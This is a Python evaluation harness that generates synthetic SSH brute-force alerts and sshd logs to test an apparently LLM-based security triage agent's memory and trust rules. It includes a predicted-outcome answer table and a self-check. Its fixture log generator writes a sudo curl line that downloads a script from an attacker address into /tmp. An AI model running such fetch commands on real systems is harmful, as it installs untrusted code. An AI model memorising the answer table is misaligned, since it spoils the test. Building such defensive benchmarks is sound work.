"""Week 9 item 8: a second stream, harder for memory. The first stream (stream.py) stays as it is, for regression.

What's new against stream.py, each aimed at a weakness the first stream couldn't show:

    unnamed range  the scanner notes don't spell out 203.0.113.192/28, so a fact must be inferred or isn't learned
    compromised    203.0.113.203, inside the scanner range while the contract still runs, logs in and downloads a
                   script (batch 8), then comes back with failed logins only (batch 11): the analyst approves it for
                   "this IP only", so any scanner fact stays trusted for the rest of the range
    wrong fact     the partner's note names a range too wide (198.51.100.144/28: the partner is .150 and .151 only).
                   The analyst promotes whatever partner fact is offered (the mistake), and 198.51.100.146, an
                   attacker inside that range, arrives on a day the analyst skips the held list (batch 7)
    gaps           scanner repeats come back after 2 to 9 days, so two rejections and CONFIRM_DAYS bite at different times
    skipped lists  on batches 7, 15 and 20 the analyst answers proposals but skips the held list (no answers there)

Same mechanics as stream.py otherwise: 20 daily batches of 3 alerts, the contract ends at batch CHANGE, scored in code
(benign: `TECHNIQUES: none`; attack: the T1110 family). Seeds other than 0 shuffle the alerts within each batch only,
so every gap stays as designed: on this stream a seed is a repeat of the same order (the model's variance), not a
different order as on stream.py.

EXPECTED holds the predicted outcome per alert for 05b and 05b-L4, written before any model ran on this stream: what
the code should do if the agents follow the trust rules. simulate() derives it from the real code with ideal agents;
compare() scores a run against it.

Run:        uv run python 09-stream-eval/stream2.py --versions 05b,05b-L4 [--seeds 0]   (model calls)
Self-check: uv run python 09-stream-eval/stream2.py --selfcheck
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import argparse  # noqa: E402
import asyncio  # noqa: E402
import ipaddress  # noqa: E402
import random  # noqa: E402
import re  # noqa: E402
from collections import Counter  # noqa: E402

import stream as base  # noqa: E402
from stream import USERS, HOSTS, VERSIONS, cited, families_found  # noqa: E402
from agent import UNVERIFIED  # noqa: E402

NAME = "stream2"
SCANNERS = ipaddress.ip_network("203.0.113.192/28")
COMPROMISED = "203.0.113.203"
PARTNERS = ("198.51.100.150", "198.51.100.151")
WIDE = ipaddress.ip_network("198.51.100.144/28")  # what the partner's note names: too wide
NEIGHBOUR = "198.51.100.146"  # an attacker inside WIDE, not the partner
BAD = "198.51.100.66"
REPEAT_ATTACKER = "198.51.100.30"
CHANGE = 15  # from this batch on the scanner contract has ended
SKIP = {7, 15, 20}  # the analyst skips the held list on these batches

NOTE = "reject: authorized scanner, our pentest vendor; its SSH login failures are authorized testing, not an attack"
PARTNER_NOTE = "reject: partner's nightly sync job (their hosts in 198.51.100.144/28); known, not an attack"
CONTRACT_NOTE = "approve: the pentest vendor's contract ended 2026-12-14; its scanners are no longer authorized"
COMPROMISED_NOTE = "approve: this scanner host is compromised (login and download); block this IP only"
NEIGHBOUR_NOTE = "approve: not the partner's host; the partner is only 198.51.100.150-151"
WRONG_NOTE = "reject: our new monitoring host, expected"
NOTED = re.compile(r"192/28|144/28|pentest|authori[sz]ed (?:scan|test)|partner|sync job|monitoring host|contract", re.I)

# s<n> scanner 203.0.113.<n>; C+ the compromised scanner logging in, C its plain return; p / q partner .150 / .151;
# w the attacker inside the wrong fact's range; a fresh attacker; A repeat attacker; B / B+ the wrongly rejected one
SCHEDULE = [
    "s200 a p", "s201 a a", "s200 q a", "s202 a p", "s201 A a",
    "a B q", "s205 w s200", "C+ a p", "s202 a a", "s206 q a",
    "C a s201", "a a p", "s205 B a", "s200 a q",
    # batch 15 on: the contract has ended (CHANGE)
    "s201 a w", "s202 a p", "B+ a s205", "s200 a A", "s206 a q", "s201 a p",
]

# Predicted per alert, before any run: (batch, token, 05b, 05b-L4). R right / W wrong / ? depends on what the learner
# proposes (a scanner fact can't be read off notes that don't name the range; the partner /31 after the wrong fact).
# The gate column: P proposed, H held (answered), H- held on a day the analyst skips the held list, - neither (already
# blocked), x depends on the learner. Not by hand: the self-check derives it with simulate() (the real store, gate and
# analyst; ideal agents that follow the trust rules) and fails if this table differs:
EXPECTED = """
1 s200 W P  W P    1 p W P  W P    2 s201 W P  W P    3 s200 W P  W P    3 q W P  W P    4 s202 W P  ? x
4 p W P  W P    5 s201 W P  ? x    5 A R P  R P    6 B R P  R P    6 q W P  R H    7 s205 W P  ? x
7 w R P  W H-    7 s200 R H-  R H-    8 C+ R P  R P    8 p R H  R H    9 s202 W P  ? x    10 s206 W P  ? x
10 q R H  R P    11 C R -  R -    11 s201 R H  R H    12 p R H  W P    13 s205 W P  ? P    13 B R P  R P
14 s200 R H  R H    14 q R H  W P    15 s201 W H-  W H-    15 w R -  R P    16 s202 W H  W H    16 p R H  ? x
17 B+ R -  R -    17 s205 W H  ? x    18 s200 W H  ? x    18 A R -  R -    19 s206 R P  R P    19 q R H  ? x
20 s201 W H-  ? x    20 p R H-  R x
"""


def expected() -> dict[tuple[int, str], tuple[str, str, str, str]]:
    """{(batch, token): (05b result, 05b gate, 05b-L4 result, 05b-L4 gate)} for the alerts EXPECTED names."""
    cells = EXPECTED.split()
    return {(int(cells[i]), cells[i + 1]): tuple(cells[i + 2:i + 6]) for i in range(0, len(cells), 6)}


def stream(batches: int = len(SCHEDULE), seed: int = 0) -> list[list[dict]]:
    """The alerts per batch with truth and tag, as stream.stream; seed != 0 shuffles the alerts within each batch."""
    taken = {REPEAT_ATTACKER, BAD, NEIGHBOUR, *PARTNERS}
    fresh = iter(i for i in range(20, 254) if f"198.51.100.{i}" not in taken
                 and ipaddress.ip_address(f"198.51.100.{i}") not in WIDE)  # no stray approval inside the wrong fact
    rng, seen, out, n = random.Random(seed), {}, [], 0
    for b, line in enumerate(SCHEDULE[:batches]):
        toks = line.split() if seed == 0 else rng.sample(line.split(), 3)
        batch, phase2 = [], b + 1 >= CHANGE
        for i, tok in enumerate(toks):
            ip = {"a": None, "A": REPEAT_ATTACKER, "p": PARTNERS[0], "q": PARTNERS[1], "w": NEIGHBOUR, "B": BAD,
                  "B+": BAD, "C": COMPROMISED, "C+": COMPROMISED}.get(tok) or \
                (f"198.51.100.{next(fresh)}" if tok == "a" else f"203.0.113.{tok[1:]}")
            last = seen.get(ip)
            if ip == COMPROMISED:
                kind, truth, tag = "compromised scanner", "attack", "first" if last is None else "repeat"
            elif ipaddress.ip_address(ip) in SCANNERS:
                kind, truth = "scanner", "attack" if phase2 else "benign"
                tag = ("after change, first" if all(x < CHANGE - 1 for x in seen.get(("b", ip), [])) else
                       "after change, repeat") if phase2 else \
                    ("first" if b < 5 else "transfer") if last is None else "repeat"
            elif ip in PARTNERS:
                kind, truth, tag = "partner", "benign", "first" if last is None else "repeat"
            elif ip == NEIGHBOUR:
                kind, truth, tag = "wrong fact", "attack", "first" if last is None else "repeat"
            elif ip == BAD:
                kind, truth = "bad feedback", "attack"
                tag = "wrongly rejected" if last is None else "escalated" if tok == "B+" else "plain repeat"
            else:
                kind, truth, tag = "attacker", "attack", "first" if last is None else "repeat"
            day, hour, host = f"2026-12-{b + 1:02d}", 2 + 3 * i, HOSTS[(b + i) % 3]
            what = "repeated failed SSH logins followed by a successful login" if tok in ("B+", "C+") else \
                "repeated failed SSH logins"
            batch.append({"batch": b + 1, "n": n, "seed": seed, "ip": ip, "kind": kind, "truth": truth, "tag": tag,
                          "tok": tok, "host": host, "day": day, "hour": hour,
                          "alert": f"SIEM alert {day} {hour:02d}:06Z: {what} on {host} from {ip}. Please investigate."})
            seen[ip], n = n, n + 1
            seen.setdefault(("b", ip), []).append(b)
        out.append(batch)
    return out


def day_log(batch: list[dict]) -> str:
    """As stream.day_log; both partner hosts and the neighbour fail on svc_sync (only the range tells them apart), and
    C+ (like B+) logs in and fetches a script."""
    lines = [f"{batch[0]['day']}T01:14:40Z host=web01 sshd[2240]: Accepted publickey for deploy from 10.0.4.12 "
             f"port 40022 ssh2"]
    for a in batch:
        t, pid = f"{a['day']}T{a['hour']:02d}", 3100 + a["n"]
        users = ["svc_sync"] * 5 if a["kind"] in ("partner", "wrong fact") else \
            USERS[:3] if a["tok"] in ("B+", "C+") else USERS
        for k, user in enumerate(users):
            lines.append(f"{t}:0{k}:{11 + k * 3}Z host={a['host']} sshd[{pid}]: Failed password for {user} from "
                         f"{a['ip']} port {51100 + k * 14} ssh2")
        if a["tok"] in ("B+", "C+"):
            lines += [f"{t}:04:02Z host={a['host']} sshd[{pid}]: Accepted password for admin from {a['ip']} port 51190 ssh2",
                      f"{t}:05:30Z host={a['host']} sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; "
                      f"COMMAND=/usr/bin/curl -s -o /tmp/u.sh http://{a['ip']}/u.sh"]
    return "\n".join(lines) + "\n"


def analyst(proposals: list[dict], batch: list[dict], held: list[dict] = (), facts: list[dict] = (),
            revokes: list[dict] = (), reconfirm: list[dict] = ()) -> dict | str:
    """The scripted analyst for this stream. Answers every proposal; on SKIP days gives no answer on the held list.
    Mistakes: the first wrong rejection of BAD (as stream.py) and promoting any fact that covers the partner, however
    wide. On "still valid?" they check properly: a scanner fact holds until the contract ends, a partner fact only if
    it leaves out the neighbour."""
    number = batch[0]["batch"]
    mistake = any(a["ip"] == BAD and a["tag"] == "wrongly rejected" for a in batch)

    def answer(ip):
        if ip == COMPROMISED:
            return COMPROMISED_NOTE
        if ipaddress.ip_address(ip) in SCANNERS:
            return CONTRACT_NOTE if number >= CHANGE else NOTE
        if ip in PARTNERS:
            return PARTNER_NOTE
        if ip == NEIGHBOUR:
            return NEIGHBOUR_NOTE
        return WRONG_NOTE if ip == BAD and mistake else "approve"

    def ends_hold(ip):  # on the held list the analyst speaks up only to block
        return ip == COMPROMISED or ip == NEIGHBOUR or (number >= CHANGE and ipaddress.ip_address(ip) in SCANNERS)
    got = {p["ip"]: answer(p["ip"]) for p in proposals}
    if number not in SKIP:
        got |= {h["ip"]: answer(h["ip"]) for h in held if ends_hold(h["ip"])}

    def scanner_fact(f):
        return ipaddress.ip_network(f["scope"]).subnet_of(SCANNERS)

    def partner_fact(f):
        return all(ipaddress.ip_address(p) in ipaddress.ip_network(f["scope"]) for p in PARTNERS[:1])
    got |= {f["id"]: "approve" if (scanner_fact(f) and number < CHANGE) or partner_fact(f)
            else "reject: not a range we know to be authorized" for f in facts}
    got |= {f"valid {f['id']}": "approve" if (scanner_fact(f) and number < CHANGE) or
            (partner_fact(f) and ipaddress.ip_address(NEIGHBOUR) not in ipaddress.ip_network(f["scope"]))
            else "reject: no longer, or never, all authorized" for f in reconfirm}
    got |= {f"scope {r['ip']}": "ip" if r["ip"] == COMPROMISED else "range" for r in revokes
            if str(got.get(r["ip"], "")).startswith("approve")}
    return got or "no answers"


def correct(a: dict, report: str) -> bool:
    ids = cited(report)
    if ids is None or UNVERIFIED in report:
        return False
    return ids == set() if a["truth"] == "benign" else bool(families_found(ids, {"T1110"}))


def ceiling_rules(batch: int) -> dict[str, str]:
    scanner = ("Since 2026-12-14 the pentest vendor's contract has ended: 203.0.113.192/28 is no longer authorized."
               if batch >= CHANGE else "203.0.113.192/28 is our pentest vendor's scanner, except 203.0.113.203 from "
               "2026-12-08 on (compromised): SSH login failures from the rest are authorized testing.")
    return {"house-scanner": scanner, "house-partner": "198.51.100.150 and 198.51.100.151 (only) are our partner's "
            "sync hosts: their SSH login failures on svc_sync are known, not attacker activity."}


def compare(rows: list[dict], version: str) -> dict[str, list]:
    """A run against EXPECTED: {"match", "differ", "open"} lists of (batch, token, expected, got) for one version."""
    exp, out = expected(), {"match": [], "differ": [], "open": []}
    col = 0 if version == "05b" else 2
    for r in rows:
        if r["version"] != version or (r["batch"], r["tok"]) not in exp:
            continue
        want = exp[r["batch"], r["tok"]]
        got_res = "R" if r["correct"] else "W"
        got_gate = "H" if r.get("held") else "P" if r.get("proposed") else "-"
        item = (r["batch"], r["tok"], f"{want[col]} {want[col + 1]}", f"{got_res} {got_gate}")
        if want[col] == "?":
            out["open"].append(item)
        else:
            gate_ok = want[col + 1] in ("x", got_gate) or (want[col + 1] == "H-" and got_gate == "H")
            out["match" if got_res == want[col] and gate_ok else "differ"].append(item)
    return out


async def simulate(version: str, infer: bool = False) -> dict[tuple[int, str], tuple[str, str]]:
    """No model calls: EXPECTED's cells, from the real pipeline graph, store, gate, blocklist and this stream's
    analyst, with ideal agents in place of the models. {(batch, token): (R | W, gate)}; gate P, H, H- (held on a day
    the analyst skips the held list) or - (neither: already blocked).
    The ideal triage maps nothing iff its real lookup shows an exempting note or a fact and today's log has no login;
    the sweep makes every alert's IP HIGH and answers "yes" (goes beyond) only after a login. The ideal learner
    proposes the ranges notes name; with `infer` it also infers the scanner /28 from the notes and, once the partner's
    wide fact is revoked or declined, a partner /31. Cells where the two learners differ are "?" in EXPECTED."""
    import tempfile

    from langchain.tools import tool
    from langchain_core.messages import AIMessage, HumanMessage
    from langgraph.checkpoint.memory import InMemorySaver
    from langgraph.store.memory import InMemoryStore
    from langgraph.types import Command

    import pipeline
    import split
    from correlate import Beyond, BeyondAnswers, Incident, Sweep
    from memory import Context

    memory = base.SPLIT if version == "05b" else base.L4[version]
    policy = split.Policy(l4=version != "05b")
    store, tenant, day = InMemoryStore(), "sim", {"batch": [], "log": "", "now": ""}

    def login(ip: str) -> bool:
        return bool(re.search(rf"Accepted \S+ for .+ from {re.escape(ip)} ", day["log"]))

    @tool
    def grep_log(pattern: str) -> str:
        """Today's log lines matching the pattern."""
        return "\n".join(x for x in day["log"].splitlines() if re.search(pattern, x)) or "no matches"

    class Triage:
        async def ainvoke(self, payload, config=None):
            alert = payload["messages"][0]["content"]
            ip = next(a["ip"] for a in day["batch"] if a["alert"] == alert)
            view = await split.memory_view(store, tenant, ip, now=day["now"], policy=policy)
            trusted = ('block rejected: "' in view or "\n- Fact " in view) and not login(ip)
            return {"messages": [HumanMessage(alert),
                                 AIMessage(f"ideal\nTECHNIQUES: {'none' if trusted else 'T1110.001'}")]}

    class Sweeper:
        async def ainvoke(self, *a, **k):
            return {"structured_response": Sweep(incidents=[
                Incident(ip=a["ip"], host=a["host"], summary="5 failed logins", severity="HIGH")
                for a in day["batch"]]), "messages": []}

    class Asker:
        async def ainvoke(self, msgs):
            ips = re.findall(r"^IP (\S+)$", msgs[1]["content"], re.M)
            return {"raw": AIMessage("ideal"), "parsing_error": None, "parsed": BeyondAnswers(
                answers=[Beyond(ip=ip, beyond="yes" if login(ip) else "no") for ip in ips])}

    class Learner:
        def with_structured_output(self, schema):
            return self

        async def ainvoke(self, msgs):
            text = msgs[1]["content"]
            notes = re.findall(r'^(o\d+) \S+ (\S+): "(.*)"$', text, re.M)
            status = dict(re.findall(r"^(\S+/\d+) \[(\w+)\]", text, re.M))
            wanted = [(str(WIDE), "the partner's nightly sync hosts; their login failures are known",
                       [k for k, _, n in notes if str(WIDE) in n])]
            if infer:
                wanted += [(str(SCANNERS), "the pentest vendor's scanners; their login failures are authorized",
                            [k for k, ip, n in notes if "pentest" in n and ipaddress.ip_address(ip) in SCANNERS])]
                if status.get(str(WIDE)) in ("revoked", "declined"):
                    wanted += [("198.51.100.150/31", "the partner's two sync hosts; their login failures are known",
                                [k for k, ip, _ in notes if ip in PARTNERS])]
            return split.Proposals(facts=[split.Proposal(scope=sc, text=t, outcomes=ids, days=30)
                                          for sc, t, ids in wanted if ids])

    real = pipeline.build_correlator, pipeline.BUILDERS[pipeline.TRIAGE], pipeline.beyond_model, split.init_chat_model
    pipeline.build_correlator, pipeline.BUILDERS[pipeline.TRIAGE], pipeline.beyond_model, split.init_chat_model = \
        (lambda *a: Sweeper()), (lambda t, m: Triage()), Asker, (lambda *a, **k: Learner())
    blocklist, out = Path(tempfile.mkdtemp()) / "blocklist.txt", {}
    blocklist.touch()
    try:
        graph = pipeline.build_pipeline([grep_log], store, InMemorySaver(), memory)
        for batch in stream():
            day.update(batch=batch, log=day_log(batch), now=f"{batch[0]['day']}T23:00:00+00:00")
            config = {"configurable": {"thread_id": f"sim-{batch[0]['batch']}"}}
            context = Context(tenant=tenant, blocklist=str(blocklist), now=day["now"])
            state = await graph.ainvoke({"alerts": [a["alert"] for a in batch]}, config, context=context)
            ask = state["__interrupt__"][0].value if state.get("__interrupt__") else {}
            if ask:
                answer = analyst(ask["proposals"], batch, ask.get("held", []), ask.get("facts", []),
                                 ask.get("revokes", []), ask.get("reconfirm", []))
                state = await graph.ainvoke(Command(resume=answer), config, context=context)
            proposed = {p["ip"] for p in ask.get("proposals", [])}
            held = {h["ip"] for h in ask.get("held", [])}
            for a, t in zip(batch, sorted(state["triaged"], key=lambda t: t["index"])):
                if a["tok"] != "a":
                    gate = ("H-" if a["batch"] in SKIP else "H") if a["ip"] in held else \
                        "P" if a["ip"] in proposed else "-"
                    out[a["batch"], a["tok"]] = ("R" if correct(a, t["messages"][-1].text) else "W", gate)
    finally:
        pipeline.build_correlator, pipeline.BUILDERS[pipeline.TRIAGE], pipeline.beyond_model, split.init_chat_model = \
            real
    return out


async def derived() -> dict[tuple[int, str], tuple[str, str, str, str]]:
    """EXPECTED as simulate() derives it: 05b, then 05b-L4 with "?" / "x" where the two ideal learners differ."""
    plain, named, inferred = await simulate("05b"), await simulate("05b-L4"), await simulate("05b-L4", infer=True)
    return {k: (*plain[k], named[k][0] if named[k][0] == inferred[k][0] else "?",
                named[k][1] if named[k][1] == inferred[k][1] else "x") for k in plain}


def table(cells: dict) -> str:
    """EXPECTED's text for derived()'s cells, six per line."""
    items = [f"{b} {tok} {r1} {g1}  {r2} {g2}" for (b, tok), (r1, g1, r2, g2) in cells.items()]
    return "\n" + "\n".join("    ".join(items[i:i + 6]) for i in range(0, len(items), 6)) + "\n"


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--versions", default="05b,05b-L4")
    parser.add_argument("--batches", type=int, default=len(SCHEDULE))
    parser.add_argument("--seeds", default="0")
    parser.add_argument("--jobs", type=int, default=4)
    parser.add_argument("--selfcheck", action="store_true")
    args = parser.parse_args()
    if not args.selfcheck:
        bad = set(args.versions.split(",")) - set(VERSIONS)
        assert not bad, f"unknown versions: {bad}"
        asyncio.run(base.main(args.versions.split(","), args.batches, [int(x) for x in args.seeds.split(",")],
                              args.jobs, sys.modules[__name__]))
        sys.exit()

    s = stream()
    flat = [a for b in s for a in b]
    tags = Counter((a["kind"], a["tag"]) for a in flat)
    print(len(flat), "alerts", dict(tags))
    assert len(s) == 20 and len(flat) == 60 and len({a["n"] for a in flat}) == 60
    assert set(expected()) == {(a["batch"], a["tok"]) for a in flat if a["tok"] != "a"}, \
        "EXPECTED names every alert but the fresh attackers"
    assert tags[("compromised scanner", "first")] == tags[("compromised scanner", "repeat")] == 1
    assert tags[("wrong fact", "first")] == tags[("wrong fact", "repeat")] == 1
    assert tags[("scanner", "after change, first")] == 5 and tags[("scanner", "after change, repeat")] == 1, tags
    assert tags[("scanner", "transfer")] == 2 and tags[("partner", "first")] == 2, tags
    assert all(a["truth"] == "attack" for a in flat if a["kind"] != "partner" and
               not (a["kind"] == "scanner" and a["batch"] < CHANGE))
    assert all(ipaddress.ip_address(a["ip"]) not in WIDE for a in flat if a["kind"] == "attacker")
    assert NOTE.count("192/28") == 0 and "144/28" in PARTNER_NOTE  # the scanner note names no range
    # gaps between repeats differ (stream.py's scanners repeat at similar gaps)
    gaps = {g for ip in {a["ip"] for a in flat if a["kind"] == "scanner"}
            for x, y in zip(*(lambda bs: (bs, bs[1:]))([a["batch"] for a in flat if a["ip"] == ip])) if (g := y - x)}
    assert gaps == {2, 3, 4, 5, 6, 7, 9}, gaps
    assert "Accepted password for admin from 203.0.113.203" in day_log(s[7]) and day_log(s[6]).count("Failed") == 15
    for sd in (1, 2):  # shuffled orders keep every batch's alerts
        assert [sorted(x["tok"] for x in b) for b in stream(seed=sd)] == [sorted(x["tok"] for x in b) for b in s]
    # the analyst: skipped held lists, the compromised scanner for this IP only, the wrong promotion, reconfirmation
    b7, b8, b16 = s[6], s[7], s[15]
    held = [{"ip": NEIGHBOUR}, {"ip": "203.0.113.200"}]
    assert analyst([], b7, held) == "no answers"  # batch 7: list skipped, the neighbour stays held
    assert analyst([], s[11], [{"ip": NEIGHBOUR}]) == {NEIGHBOUR: NEIGHBOUR_NOTE}
    rev = [{"ip": COMPROMISED, "fact": "fact:203.0.113.192/28"}]
    assert analyst([{"ip": COMPROMISED}], b8, (), (), rev) == {COMPROMISED: COMPROMISED_NOTE, f"scope {COMPROMISED}": "ip"}
    wide = {"id": "fact:198.51.100.144/28", "scope": "198.51.100.144/28"}
    pair = {"id": "fact:198.51.100.150/31", "scope": "198.51.100.150/31"}
    scan = {"id": "fact:203.0.113.200/29", "scope": "203.0.113.200/29"}
    assert analyst([], s[3], (), [wide, pair, scan]) == {w["id"]: "approve" for w in (wide, pair, scan)}
    v = analyst([], s[9], (), (), (), [wide, pair, scan])
    assert v[f"valid {wide['id']}"].startswith("reject") and v[f"valid {pair['id']}"] == v[f"valid {scan['id']}"] == "approve"
    assert analyst([], b16, (), (), (), [scan])[f"valid {scan['id']}"].startswith("reject")
    assert analyst([{"ip": "203.0.113.202"}], b16, (), (), [{"ip": "203.0.113.202", "fact": scan["id"]}]) == \
        {"203.0.113.202": CONTRACT_NOTE, "scope 203.0.113.202": "range"}
    assert analyst([], s[14], [{"ip": "203.0.113.201"}]) == "no answers"  # batch 15: skipped, the change unanswered
    assert analyst([], b16, [{"ip": "203.0.113.205"}]) == {"203.0.113.205": CONTRACT_NOTE}
    # compare(): R/W and the gate against EXPECTED; "?" is reported as open
    rows = [{**a, "version": "05b", "correct": a["kind"] == "attacker", "held": False, "proposed": True} for a in flat]
    got = compare(rows, "05b")
    assert len(got["match"]) + len(got["differ"]) + len(got["open"]) == len(expected()) and not got["open"]
    assert (6, "B", "R P", "W P") in got["differ"] and (1, "s200", "W P", "W P") in got["match"]
    assert compare([{**r, "version": "05b-L4"} for r in rows], "05b-L4")["open"]
    already = [{**a, "version": "05b", "correct": True, "held": False, "proposed": False} for a in flat
               if (a["batch"], a["tok"]) == (11, "C")]
    assert compare(already, "05b")["match"] == [(11, "C", "R -", "R -")]  # neither proposed nor held: blocked
    # EXPECTED is what the real code does with ideal agents (no model calls)
    sim = asyncio.run(derived())
    assert sim == expected(), {k: (expected().get(k), v) for k, v in sim.items() if expected().get(k) != v}
    partner = {k: v for k, v in sim.items() if k[1] in ("p", "q")}
    assert sum(v[2] == "R" for v in partner.values()) == 4 and sum(v[2] == "?" for v in partner.values()) == 2
    print("ok")
